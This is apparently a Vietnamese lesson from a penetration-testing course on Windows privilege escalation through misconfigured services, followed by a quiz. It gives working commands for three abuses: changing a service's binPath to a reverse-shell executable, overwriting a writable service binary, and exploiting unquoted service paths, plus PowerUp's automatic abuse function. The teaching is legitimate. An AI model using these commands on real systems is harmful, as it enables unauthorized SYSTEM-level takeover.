# 3. Dịch vụ cấu hình sai

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu dịch vụ Windows chạy bằng SYSTEM, và ba kiểu cấu hình sai (quyền sửa service, binary ghi được, unquoted service path) biến quyền ghi thành thực thi bằng SYSTEM.

</div>

## Hiểu: dịch vụ Windows

Dịch vụ (service) là chương trình nền, **phần lớn chạy dưới quyền SYSTEM**. Mỗi service có: đường dẫn tới file thực thi (`BINARY_PATH_NAME`), tài khoản chạy, và một ACL quy định ai được sửa/khởi động nó.

Nếu bạn — user thường — có thể *tác động* tới cái mà SYSTEM thực thi, bạn chạy được code bằng SYSTEM. Ba kiểu cấu hình sai phổ biến:

## Kiểu 1 — Quyền sửa cấu hình service

Nếu bạn có quyền thay đổi service (`SERVICE_CHANGE_CONFIG`), bạn đổi luôn binary mà nó chạy.

```powershell
# Kiểm tra quyền trên các service bằng accesschk (Sysinternals)
accesschk.exe /accepteula -uwcqv <username> *
# tìm service bạn có SERVICE_ALL_ACCESS hoặc SERVICE_CHANGE_CONFIG
```

### Ví dụ: đổi binPath rồi restart

```powershell
# Đổi file service chạy thành lệnh của bạn (thêm user admin, hoặc reverse shell)
sc.exe config <ServiceName> binPath= "C:\Windows\Temp\rev.exe"
sc.exe stop <ServiceName>
sc.exe start <ServiceName>     # SYSTEM chạy rev.exe của bạn
```

## Kiểu 2 — Binary của service ghi được

Nếu bạn không sửa được cấu hình nhưng *ghi đè được file .exe* mà service chạy, chỉ cần thay file rồi restart service.

```powershell
# Kiểm tra quyền ghi lên file của service
accesschk.exe /accepteula -quvw "C:\Program Files\VulnApp\service.exe"
# nếu thấy FILE_ALL_ACCESS / WRITE cho nhóm của bạn:
copy /y rev.exe "C:\Program Files\VulnApp\service.exe"
sc.exe stop VulnApp & sc.exe start VulnApp
```

## Kiểu 3 — Unquoted service path

Khi `BINARY_PATH_NAME` có **dấu cách và không đặt trong ngoặc kép**, Windows thử lần lượt nhiều đường dẫn khi khởi động service:

```
C:\Program Files\Vuln App\service.exe
```

Windows sẽ thử theo thứ tự:
```
C:\Program.exe
C:\Program Files\Vuln.exe        ← nếu bạn ghi được C:\Program Files\
C:\Program Files\Vuln App\service.exe
```

Nếu bạn ghi được vào một thư mục trung gian, đặt file `.exe` đúng tên vào đó → SYSTEM chạy nó trước.

```powershell
# Tìm service có đường dẫn không ngoặc kép và có dấu cách
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """"
# Kiểm tra quyền ghi thư mục trung gian
accesschk.exe /accepteula -uwdq "C:\Program Files\"
```

::: tip PowerUp tự làm hết
```powershell
Import-Module .\PowerUp.ps1
Invoke-AllChecks          # liệt kê cả 3 kiểu trên + gợi ý
# ví dụ khai thác tự động:
Invoke-ServiceAbuse -Name '<VulnSvc>' -UserName 'domain\you'
```
:::

## Chứng minh

Trên máy Windows có service cấu hình sai (nhiều máy HTB), dùng `accesschk`/PowerUp để tìm và khai thác, lấy shell SYSTEM.

**Câu hỏi vì sao:** Vì sao cả ba kiểu trên đều quy về cùng một nguyên lý?

::: details Đáp án
Cả ba đều là: *một tiến trình đặc quyền (service chạy SYSTEM) thực thi thứ mà người ít quyền kiểm soát được* — cấu hình service, file binary, hoặc đường dẫn mà Windows phân giải. Giống hệt nguyên lý PATH hijack/cron ở [Linux](/linux-privesc/suid): quyền ghi + bị tiến trình đặc quyền thực thi = leo thang. Phòng thủ: siết ACL service/thư mục, luôn đặt đường dẫn trong ngoặc kép.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Dịch vụ Windows đáng để tấn công vì sao?</p>
<ul class="mcq-opts">
<li>Vì chúng chạy nhanh</li>
<li data-correct="true">Vì phần lớn chạy dưới quyền SYSTEM — tác động được cái chúng thực thi nghĩa là chạy code bằng SYSTEM</li>
<li>Vì chúng không có ACL</li>
<li>Vì chúng luôn ghi được</li>
</ul>
<div class="mcq-exp">

Nếu bạn sửa được cấu hình, ghi đè binary, hoặc chèn vào đường dẫn phân giải → SYSTEM chạy code của bạn.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. "Unquoted service path" bị khai thác khi nào?</p>
<ul class="mcq-opts">
<li>Khi service chạy bằng user thường</li>
<li>Khi đường dẫn đặt trong ngoặc kép</li>
<li data-correct="true">Khi đường dẫn có dấu cách, không ngoặc kép, và bạn ghi được vào một thư mục trung gian</li>
<li>Khi service đã tắt</li>
</ul>
<div class="mcq-exp">

Windows thử lần lượt các đường dẫn; đặt `.exe` đúng tên vào thư mục trung gian ghi được → SYSTEM chạy nó trước.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Công cụ Sysinternals nào hay dùng để kiểm tra quyền trên service/file?</p>
<ul class="mcq-opts">
<li>procexp</li>
<li data-correct="true">accesschk</li>
<li>notepad</li>
<li>tasklist</li>
</ul>
<div class="mcq-exp">

`accesschk` cho biết nhóm/người dùng của bạn có quyền gì trên một service hay file — nền của việc tìm cấu hình sai.

</div>
</div>

→ Tiếp theo: [4. Registry & MSI](/windows-privesc/registry-msi)
